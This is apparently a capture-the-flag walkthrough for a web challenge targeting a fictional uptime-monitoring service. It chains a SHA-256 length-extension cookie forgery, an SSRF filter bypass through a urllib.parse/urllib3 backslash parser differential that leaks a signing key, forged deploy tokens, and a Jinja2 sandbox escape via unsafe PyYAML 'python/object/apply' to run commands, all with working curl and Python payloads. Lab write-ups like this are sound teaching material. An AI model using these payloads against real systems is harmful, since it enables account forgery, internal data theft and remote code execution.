# Pulse — Web — Walkthrough

You are given one thing: a URL. No source, no account, no hint about what is vulnerable. This
walkthrough is written the way the box is actually solved — as a black-box session, in order,
where **every move is forced by something the application just showed you**. Nothing below is
guessed: each step states the observation, the inference that observation forces, and the request
that tests it. All requests and responses are real, captured against a live instance (the target
base is written `$T`; set it to your instance URL).

```bash
T="https://YOUR-INSTANCE"      # e.g. https://887lo97r00i3.ctfhub.io
```

**Target:** a status/uptime monitoring SaaS. **Goal:** code execution, read `/flag`.

The path is five linked primitives:

1. A signed session cookie forged with a **hash length-extension** attack → the internal console.
2. The console's **internal control-plane API** discloses the fleet inventory and the notification
   template context.
3. The **ops session** authorises a monitors API that **fetches URLs server-side (SSRF)**.
4. The SSRF's resolve-and-block filter is defeated by a **URL parser differential** (`urllib.parse` vs
   `urllib3`), reaching the config store — which holds a **deploy *signing key***, not a token.
5. You **mint a deploy token** with that key, which reaches a **real, patched Jinja2 sandbox** — and the
   escape is an **unsafe-YAML deserialization** through a template helper → RCE.

---

## Scenario & methodology

**The scenario.** Pulse is a status- and uptime-monitoring SaaS — the kind of product a company points
its customers at to see "all systems operational," and that its own on-call engineers use internally to
watch their fleet. You are an outside attacker with nothing but the URL: no account, no credentials, no
source. The public face is an ordinary status page; everything interesting sits behind a trust
boundary. The whole challenge is one connected story about a single bad habit running through the
company's engineering — **they sign things by hand, with `sha256(key ‖ data)`, and keep their keys in a
reachable config store.** You break into that habit from two different angles and let the second finish
what the first started.

**The methodology, as one connected chain.** You start by *using the product*, because a black-box
target reveals its shape through its own features. The public page sets no cookie, but its footer
advertises a **shared private status page** — a real feature of these products. Opening that link hands
you a signed session cookie: `base64url(claims) "." sha256`, a home-rolled signature over a query-string
of claims, one of which is `aud=status-public`. An *audience* claim implies other audiences, and asking
for `/internal` confirms it — the app refuses you and names the audience it wants, `ops-internal`. So
the objective is fixed with no guessing: produce a validly-signed session whose audience is
`ops-internal`. Editing the claim and replaying fails (the signature catches it), but because the MAC is
`sha256(secret ‖ message)` and not HMAC, it is vulnerable to a **hash length-extension attack**: you
append `&aud=ops-internal` to the signed blob and compute a valid signature for the extended message
*without the key*, and since the server parses claims last-write-wins, the appended audience wins. The
one unknown — the secret's length — is not a guess either; the signature check is an oracle you
brute-force until it accepts. That forged cookie opens the staff console.

The console is deliberately not a page full of secrets — it is a thin shell that loads its data from an
internal control-plane API, exactly like a real single-page app. Its JavaScript points you at
`/internal/api/overview` and `/internal/api/fleet`; querying those with the forged session gives you the
internal map as plain inventory — the fleet nodes, a `config-agent` on port 8200 on each, and a
`notifications` renderer that self-documents its template context (including a helper named `block`) and
declares itself `scope: deploy`, needing a credential at `config:pulse/deploy`. Nothing narrates an
attack; it is the recon a real operator would see, and turning it into access is on you.

That turn runs through the monitors feature. A monitoring product checks a target by **fetching it**, so
creating a monitor makes the server issue an outbound request to a URL you choose and store the reply —
a server-side request forgery you can read back. The config-agent is at `127.0.0.1:8200`, and pointing
the monitor straight there is refused: a resolve-and-block filter rejects loopback in every spelling.
The non-obvious way in is that **the parser that validates the URL and the parser that fetches it are
different**. The validator reads the host with `urllib.parse`; the fetch runs the original URL through
`requests`/`urllib3`. Feed them `http://127.0.0.1:8200\@monitored-site.test/../v1/kv/pulse/deploy` and
they disagree: `urllib.parse` reads the host as `monitored-site.test` (unresolvable, so the filter lets
it through), while `urllib3` treats the `\` as `/`, connects to `127.0.0.1:8200`, and the leftover `/..`
normalises server-side onto the real route. The validator guards a target the fetcher never visits, and
the config entry comes back in the monitor's response preview.

Here the chain loops back on itself, which is what keeps it from reading as five unrelated bugs. What
you read out of the config store is not a ready-made token — it is a **deploy *signing key***, a second
home-rolled key, separate from the session key you length-extended. That is the real payoff: with it you
**mint a deploy token yourself**, in the same `base64url(payload) "." sha256(key ‖ payload)` scheme, with
`aud=deploy`. The SSRF is a genuine privilege escalation from a read-only ops session up to a deploy
credential, tying the end of the chain back to the signing weakness at its start.

The deploy token unlocks the last surface, the template renderer, where the final non-obvious idea
lives. `{{ 7*7 }}` proves Jinja2 injection and you reach for the classic object-graph walk to `os` — but
every gadget (`cycler.__init__`, `''.__class__.__mro__`, even the `|attr` trick) returns a hard
`SecurityError`. This is a **real, patched `SandboxedEnvironment`**, and against a current sandbox with a
clean context there is no generic escape — that is the entire point of the sandbox. So the escape is not
the engine but **what the app handed the template**: the `helpers.block` method the overview advertised,
which parses author "blocks" as YAML with an *unsafe* loader. `helpers.block('!!python/object/apply:...')`
deserialises straight into command execution. Calling that helper is perfectly legal inside the sandbox —
an ordinary method on an exposed object — which is exactly how modern Jinja2 sandbox escapes land in the
wild: not by beating the sandbox, but by reaching a sink it was never guarding.

**Why it hangs together.** Every step is forced by the evidence the previous one produced — the audience
name from a 403, the secret length from an oracle, the internal map from the console's own API, the SSRF
target from that map, the parser differential from the fact that validator and fetcher are different
libraries, and the sink from the context the renderer documents about itself. Nothing is brute-forced
blindly and nothing is guessed, and the spine of the whole thing is one realistic failure — home-rolled
`sha256(key ‖ data)` signing plus keys left in a reachable config store — exploited from both ends.

The rest of this document is the same chain as a live, step-by-step transcript.

---

## Step 0 — Recon: read what the app tells you about itself

The root is an ordinary public status page (components, uptime bars, past incidents) and sets no
cookie. Read it, and its footer advertises a feature worth following — a **shared status page**:

```bash
$ curl -s $T/ | grep -o '/shared/[a-z0-9-]*'
/shared/eu-west-1
```

Status products let a workspace expose a *private* status page through a shareable link. Open it and
look at the headers — opening the share link hands you a signed, scoped session:

```bash
$ curl -sD- -o /dev/null $T/shared/eu-west-1
HTTP/1.1 200 OK
Server: nginx/1.28.3
Set-Cookie: pulse_sess=dj0xJnBhZ2U9ZXUtd2VzdC0xJmF1ZD1zdGF0dXMtcHVibGljJmlhdD0xNzk1MDg4NDkz.b7e10e8e99cec80823f5d92d36d2a7a1cf86ac547d0467568d47c402ce4e1d95; Max-Age=86400; Path=/; SameSite=Lax
```

A server-signed token you are handed for opening a share link is always worth taking apart. Its value
has an obvious structure: two blobs separated by a single `.`. The left blob is `base64url`; decode it.

```bash
$ echo 'dj0xJnBhZ2U9ZXUtd2VzdC0xJmF1ZD1zdGF0dXMtcHVibGljJmlhdD0xNzk1MDg4NDkz' | base64 -d
v=1&page=eu-west-1&aud=status-public&iat=1795088493
```

So the token is **claims + a trailer**:

```
pulse_sess = base64url("v=1&page=…&aud=status-public&iat=…") "." b7e10e8e…1d95
                        └──────────── payload ────────────┘     └──── trailer ────┘
```

The payload is a querystring of claims. One claim stands out: `aud=status-public` — an *audience*.
Audiences exist to separate who-may-do-what, which tells you there are other audiences and other
views. The trailer is `b7e10e8e…1d95`: 64 hex characters = 256 bits. A 256-bit tag over a payload is a
signature, almost certainly **SHA-256**. That is the shape of the whole entry: a signed session whose
`aud` claim gates access, and you have been given the lowest-privilege one.

The natural next probe is to find a view that a *different* audience would open. The word `internal`
is the obvious candidate for any product, so ask for it — carrying the session you were given:

```bash
$ curl -s $T/internal -b "pulse_sess=dj0x…1d95"
{"error":"session audience 'status-public' may not open this view;
          /internal requires a session with audience 'ops-internal'"}
```

This single response hands you the entire objective of Step 1, with no guessing required:

- `/internal` exists and is gated **by the session's audience**, not by a password or IP.
- Your audience is `status-public`; the audience it wants is **`ops-internal`**.

You do not need to find the required value — the app named it. You only need a validly-signed session
whose audience is `ops-internal`.

---

## Step 1 — Forge an `ops-internal` session by hash length extension

### 1.1 Confirm the signature actually guards the claim

The cheapest thing to try first is the naive one: change `status-public` to `ops-internal` in the
payload and re-send with the **same** trailer. If the server does not really verify the signature,
you win immediately. Re-encode the edited payload and present it back in the `pulse_sess` cookie:

```bash
# payload edited to aud=ops-internal, trailer left unchanged
$ curl -s $T/internal -b "pulse_sess=<edited-payload>.b7e10e8e…1d95"
{"error":"no valid session; a signed session is required"}
```

Rejected. The error changed from the *audience* complaint (403) to a *signature* complaint (401):
editing one byte of the payload invalidated the trailer, which proves the trailer is a MAC computed
over the payload. You cannot edit a claim. You have to produce a **new, valid** signature for a
payload that ends up with `aud=ops-internal` — without the signing key.

### 1.2 Why this particular signature can be forged

You cannot see the server's code, so you reason about how a status page most likely signs a cookie
like this. The trailer is a bare SHA-256 with no visible structure (no HMAC wrapper is observable, no
`v1:`/`alg` prefix, no separate salt). The overwhelmingly common home-rolled construction — the one
developers reach for when they "sign" a string with SHA-256 by hand — is:

```
trailer = sha256( SECRET || payload )
```

and that exact construction has a classic, decisive weakness. SHA-256 is a **Merkle–Damgård** hash:
it processes the message in 64-byte blocks, and its output *is* its full internal state after the last
block. So if you know `sha256(SECRET||payload)` and the **length** of `SECRET||payload`, you can load
that digest back in as the hash state and keep hashing more bytes — computing

```
sha256( SECRET || payload || glue || suffix )
```

for any `suffix` you choose, **without ever knowing `SECRET`**. `glue` here is the exact padding
SHA-256 would have appended to `SECRET||payload` internally (a `0x80` byte, zero padding, and the
64-bit bit-length). This is a **hash length-extension attack**, and it applies whenever a server
verifies `sha256(secret||message)` — which is precisely the construction you hypothesised.

Important: this is a *hypothesis you can test*, not a guess you have to trust. If the construction is
something else (HMAC, a different order, a salt), the forged token simply will not validate and you
lose nothing. A forged token that *is* accepted is proof the construction was `sha256(secret||msg)`.

### 1.3 Pick the suffix: make the appended claim win

Length extension lets you *append* bytes; it cannot change the original `aud=status-public` already in
the payload. So the forged payload will contain **both** audiences:

```
v=1&page=…&aud=status-public&iat=…   ‖ glue ‖   &aud=ops-internal
└──────── original payload ───────┘           └─ your suffix ─┘
```

Whether that helps depends on how the server parses duplicate claims. Querystring parsers commonly
fold duplicates **last-write-wins** (building a dict, later keys overwrite earlier ones). If so, the
trailing `aud=ops-internal` overrides the original. You do not have to know this in advance — the
response will tell you: if last-wins, you get the dashboard (`200`); if first-wins, you get a `403`
that still says `status-public` (valid signature, wrong audience), and you would instead override via
a different claim position. Choose `suffix = "&aud=ops-internal"` and find out.

### 1.4 The one unknown — the secret's length — is an oracle, not a guess

The forge needs `len(SECRET||payload)`. You know `len(payload)` exactly (you decoded it). You do not
know `len(SECRET)` — but you do not have to: the server's own signature check is a **length oracle**.
For each candidate secret length `L`, compute the matching `glue` and extended digest, send the token,
and read the status code:

- wrong `L` → wrong `glue` → signature fails → **401**;
- right `L` → signature validates → the audience check runs → **200** (or 403 if first-wins).

So you simply walk `L = 1, 2, 3, …` until the response stops being 401. That is enumeration with
verification — the opposite of guessing. In practice the loop lives in a script (`solve/solve.py`
ships a dependency-free SHA-256 so there is nothing to install). Watching the oracle flip:

```text
$ python3 solve/solve.py $T
[*] public session payload: b'v=1&page=eu-west-1&aud=status-public&iat=1795088493'
[*] signature             : b7e10e8e99cec80823f5d92d36d2a7a1cf86ac547d0467568d47c402ce4e1d95
    secret_len=10 -> 401
    secret_len=11 -> 401
    secret_len=12 -> 401
    secret_len=13 -> 401
    secret_len=14 -> 401
    secret_len=15 -> 200   <-- signature valid AND aud=ops-internal accepted
[+] secret length found   : 15
```

At `L = 15` the response is **200** — the forged session is accepted *and* the appended
`aud=ops-internal` won the parse (last-write-wins confirmed). `/internal` returns the operations
console. Entry achieved, with a forged staff session built from nothing but the share-link cookie.

> Why this works through the platform's reverse proxy: the whole attack is an ordinary `pulse_sess`
> cookie value and a normal `GET`. There is no malformed framing, no header smuggling, nothing an
> upstream nginx would normalise or reject — identical in the lab and on the hosted instance.

---

## Step 2 — Pivot through the console's own control-plane API

`/internal` is not a page full of secrets — it is a thin console shell. Viewing its source, the only
thing of interest is the script that populates it:

```bash
$ curl -s $T/internal -b "pulse_sess=<forged ops session>" | sed -n '/<script>/,/<\/script>/p'
<script>
  const API = "/internal/api";
  fetch(API + "/overview", {credentials:"include"}) ...
  fetch(API + "/fleet",    {credentials:"include"}) ...
</script>
```

The console renders itself from an internal control-plane API under `/internal/api/`, authorised by the
same ops session cookie you hold. So query those endpoints directly instead of scraping rendered HTML
(from here on, `-b "pulse_sess=<forged ops session>"` rides along on every request):

```bash
$ curl -s $T/internal/api/overview -b "pulse_sess=<forged>" | jq
{
  "workspace": "pulse-eu-west-1",
  "region": "eu-west-1",
  "services": [
    { "name": "config-agent",  "kind": "kv",         "check": "http://127.0.0.1:8200/v1/kv/pulse/deploy" },
    { "name": "notifications", "kind": "templating", "api": "/api/v1/notification-templates/render",
      "scope": "deploy", "credential": "config:pulse/deploy",
      "context": ["incident", "severity", "region", "event", "helpers"],
      "helpers": ["upper", "link", "block"] }
  ]
}
```

Note what is **not** here: no API key. The console authorises its own backend calls with the session,
not a stealable bearer token. Every field is something the console genuinely needs, and together they
are the internal map:

- a `config-agent` of kind `kv`, whose health-**check** URL is `…:8200/v1/kv/pulse/deploy`: an internal
  key/value service on port 8200 holding a `pulse/deploy` entry.
- a `notifications` service of kind `templating` at `/api/v1/notification-templates/render`. It is
  `scope: deploy` and its `credential` is `config:pulse/deploy` — a *deploy-scoped* action, not
  something your read-only ops session can call; it needs a credential kept in the config store. It
  also self-documents the template **context** it renders with (`incident`, `severity`, `region`,
  `event`, `helpers`) and the methods on `helpers` (`upper`, `link`, `block`). Hold onto both the
  `config:pulse/deploy` credential and `block` — they matter in Steps 4–5.

`/fleet` is the node inventory the console's table is built from:

```bash
$ curl -s $T/internal/api/fleet -b "pulse_sess=<forged>" | jq -c '.nodes[] | {host, services}'
{"host":"ingest-1.eu-west-1.pulse.internal","services":[{"name":"ingest","port":8080},{"name":"config-agent","port":8200}]}
{"host":"ingest-2.eu-west-1.pulse.internal","services":[{"name":"ingest","port":8080},{"name":"config-agent","port":8200}]}
```

You now have the internal picture entirely from the console's own data: named fleet hosts, and the
fact that **every fleet node also runs the `config-agent` on port 8200**. None of it explains how to
attack anything — it is the inventory a real ops console shows its operators. Turning it into access is
the next two steps, and that part is on you.

---

## Step 3 — The ops session authorises a URL-fetching monitors API (SSRF)

The monitors API is a first-party console feature, so it is authorised by the session — no separate
key. Without the ops session it refuses you; with it, it works:

```bash
$ curl -s -X POST $T/api/v1/monitors -d '{"url":"http://example.com"}'
{"error":"no valid session; a signed session is required"}
```

A monitoring product checks a target by **fetching it**. So a created monitor makes the server issue an
outbound request to the `url` you give it — a server-side request forgery whose response you can read
back from the stored health check. Step 2 already handed you a URL worth reaching from inside: the
`config-agent` at `127.0.0.1:8200`. The only question is the monitor's target filter.

---

## Step 4 — Defeat a resolve-and-block SSRF filter with a URL parser differential

### 4.1 The filter blocks loopback in every spelling

`/overview` gave you the config-agent's check URL, `http://127.0.0.1:8200/v1/kv/pulse/deploy`, and said
its `credential` lives at `config:pulse/deploy`. Point a monitor straight at it:

```bash
$ curl -s -X POST $T/api/v1/monitors \
    -b "pulse_sess=<forged>" -H 'Content-Type: application/json' \
    -d '{"url":"http://127.0.0.1:8200/v1/kv/pulse/deploy"}'
{"error":"monitor target not permitted"}
```

It is a **resolve-and-block** filter: it resolves the host and refuses private/loopback ranges. Every
spelling of loopback resolves to the same place and is refused identically — no encoding gap:

```text
http://127.0.0.1:8200/...   -> 422 monitor target not permitted
http://0.0.0.0:8200/...     -> 422 monitor target not permitted
http://[::1]:8200/...       -> 422 monitor target not permitted
http://2130706433:8200/...  -> 422 monitor target not permitted   (decimal 127.0.0.1)
```

### 4.2 Make the validator and the fetcher disagree on the host

A resolve-and-block filter has a structural weakness: **the component that validates the host and the
component that makes the request are different URL parsers**, and if you can make them read a different
host out of one string, the check guards a target you never reach. Here the validator reads the host
with Python's `urllib.parse`, then hands the *original* URL to `requests` (urllib3) to fetch. Those two
parsers disagree on a URL whose authority contains a backslash:

```
http://127.0.0.1:8200\@monitored-site.test/../v1/kv/pulse/deploy
```

- **`urllib.parse`** (the validator) treats `\` as an ordinary character, so everything up to the last
  `@` is userinfo and the host is **`monitored-site.test`** — a public name it cannot resolve, which
  this filter lets through (it only blocks what it can *prove* resolves internal).
- **urllib3** (requests) follows the WHATWG rule that `\` in the authority is a `/`, so the authority
  ends at the backslash: it connects to **`127.0.0.1:8200`**, and the remainder — `/..%5c@monitored-site.test/../v1/kv/pulse/deploy` — is just the request path. The leading `/..` is then normalised away **server-side** by the config-agent's router, landing the request on the real `/v1/kv/pulse/deploy`.

Validator sees `monitored-site.test`; `requests` hits `127.0.0.1:8200`. Fire it:

```bash
$ curl -s -X POST $T/api/v1/monitors -b "pulse_sess=<forged>" \
    -d '{"url":"http://127.0.0.1:8200\\@monitored-site.test/../v1/kv/pulse/deploy"}'
{… "last_check":{"status_code":200,"latency_ms":3,
  "body_preview":"[{\"CreateIndex\":42,\"Key\":\"pulse/deploy\",\"ModifyIndex\":73,\"Value\":{\"deploy_signing_key\":\"dk_c4f9a1e07b3d8625\",\"smtp_relay\":\"smtp://relay.eu-west-1.pulse.internal:587\"}}]\n"}}
```

The monitor's short **response preview** carries the whole KV entry — and the credential at
`config:pulse/deploy` is not a ready-made bearer token but a **deploy *signing key***,
`dk_c4f9a1e07b3d8625`. That is the real payoff: with the key you can *mint* deploy tokens yourself.

---

## Step 5 — Escape a real Jinja2 sandbox via an unsafe-YAML helper → RCE

### 5.1 Mint a deploy token with the stolen key, then detect the injection

The renderer is the deploy-scoped endpoint from Step 2; with only the ops session it refuses you
(`{"error":"deploy credential required"}`), which is exactly why Step 4 was necessary. But Step 4 gave
you a signing *key*, not a token — so forge the token yourself, in the same home-rolled scheme the
whole app uses (`base64url(payload) "." sha256(DEPLOY_KEY + payload)`, `aud=deploy`):

```python
import base64, hashlib, time
key = b"dk_c4f9a1e07b3d8625"                       # read from config:pulse/deploy in Step 4
p   = b"v=1&aud=deploy&iat=%d" % int(time.time())
tok = base64.urlsafe_b64encode(p).rstrip(b"=").decode() + "." + hashlib.sha256(key + p).hexdigest()
```

Present the forged token and probe for templating with arithmetic:

```bash
$ curl -s -X POST $T/api/v1/notification-templates/render \
    -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' \
    -d '{"template":"{{ 7*7 }} alerts"}'
{"message":"49 alerts"}
```

`49` — the `{{ … }}` expression evaluated. Server-side template injection, Jinja2 syntax. The reflex
is the standard object-graph walk to `os`, e.g. `cycler.__init__.__globals__…`.

### 5.2 The sandbox is real — the classic gadgets are dead

Try them, and every interpreter-internal gadget is refused — not filtered, but raised as a hard
`SecurityError`:

```text
{{ cycler.__init__.__globals__ }}  -> 400 {"detail":"SecurityError"}
{{ ''.__class__.__mro__ }}         -> 400 {"detail":"SecurityError"}
{{ ''|attr('__class__') }}         -> 200 {"message":""}        (attr-filter bypass: also closed)
{{ cycler.__init__ }}              -> 400 {"detail":"SecurityError"}
```

This is Jinja2's `SandboxedEnvironment`, and it is patched: it intercepts every unsafe attribute
access, by `.`, by `[]`, and by the `|attr` filter alike. `__class__`, `__mro__`, `__subclasses__`,
`__globals__` — all come back empty or error. Against a current sandbox with a clean context there is
**no generic escape**; that is the entire point of the sandbox. So stop attacking the engine, and look
at what the application *handed* the template.

### 5.3 Escape through an exposed object, not the interpreter

`/overview` documented the render context in Step 2: `incident, severity, region, event, helpers`, and
the methods on `helpers`: `upper, link, **block**`. `upper`/`link` are formatting; `block` is the
interesting one — a "block" in notification land is a rich structured payload (buttons, fields,
dividers). Probe it:

```text
{{ helpers.block('a: 1') }}            -> 200 {"message":"{'a': 1}"}
{{ helpers.block('[1, 2, 3]') }}       -> 200 {"message":"[1, 2, 3]"}
```

`helpers.block()` parses its argument as **YAML**. Calling it is sandbox-legal — it is a normal
(non-dunder) method on an exposed object, so the sandbox never objects. And a YAML parser is only safe
if it is the *safe* loader. PyYAML's full/unsafe loader resolves the `!!python/object/apply` tag, which
**constructs arbitrary Python objects — i.e. calls arbitrary callables**. Test whether this parser is
the unsafe one by asking it to apply a harmless function:

```text
{{ helpers.block('!!python/object/apply:time.time []') }}  -> 200 {"message":"1795087950.94..."}
```

It resolved and *called* `time.time()` — the loader is unsafe. From here, RCE is a YAML deserialization
gadget: apply `subprocess.check_output` to the command, and the return value (the command's output)
comes straight back in `message`:

```bash
$ curl -s -X POST $T/api/v1/notification-templates/render \
    -H "Authorization: Bearer $tok" -H 'Content-Type: application/json' \
    -d '{"template":"{{ helpers.block('"'"'!!python/object/apply:subprocess.check_output [[\"cat\", \"/flag\"]]'"'"') }}"}'
{"message":"b'pulse{7c1f9e3a8b5d42069af3e1c2d4b5a6e7}\\n'"}
```

The sandbox was never broken — it held perfectly. The code execution came from a **sandbox-allowed
method that reaches an unsafe deserializer**, which is exactly how modern Jinja2 sandbox escapes land
in the real world (a public method reaching `pickle.loads`/`yaml.load`, an ORM traversal, a
user-controlled environment option — not an interpreter-internals gadget). Code execution on the
application server, and the flag.

```
pulse{7c1f9e3a8b5d42069af3e1c2d4b5a6e7}
```

`solve/solve.py` runs the whole chain unattended.

---

## The chain in one view

| # | Observation (black-box) | Inference it forces | Result |
|---|---|---|---|
| 0 | The footer's **shared status page** link (`/shared/…`) sets a signed `pulse_sess` cookie; `/internal` 403s naming `aud=ops-internal` | A SHA-256-signed share session gated by an audience claim; you hold the low one | Objective: a validly-signed `ops-internal` session |
| 1 | Editing a claim → 401 (sig fails); no HMAC structure visible | MAC is `sha256(secret‖payload)` → length-extendable; `/internal` is a length oracle | Forge `…&aud=ops-internal`, brute-force `len(secret)=15` → dashboard |
| 2 | `/internal` is a shell; its control-plane API `/internal/api/*` returns the fleet inventory + the notification template context | Query the API with the ops session; no key is handed out | Fleet hosts, `config-agent` on :8200 per node, `helpers` incl. `block` |
| 3 | `/api/v1/monitors` needs the *session* (no key), fetches the target | Monitor = SSRF whose response you can read | SSRF primitive |
| 4 | Loopback → 422 in every spelling (resolve-and-block) | Validator (`urllib.parse`) and fetcher (`urllib3`) disagree on `\` in the authority → `http://127.0.0.1:8200\@x/../…` validates as `x` but connects to loopback | Deploy **signing key** `dk_…` from `config:pulse/deploy` |
| 5 | Forge a deploy token with the key (`aud=deploy`); `{{7*7}}`→49; every interpreter gadget → `SecurityError` (real sandbox); `helpers.block()` parses YAML | Escape via an exposed method, not the engine: `!!python/object/apply` in an unsafe YAML load | RCE → flag |

Every arrow is forced by the response of the step before it. Nothing is brute-forced blindly, no
path is guessed, and no boundary is crossed by luck — the application discloses, at each stage,
exactly what the next stage needs, and the work is in recognising it and building the request.
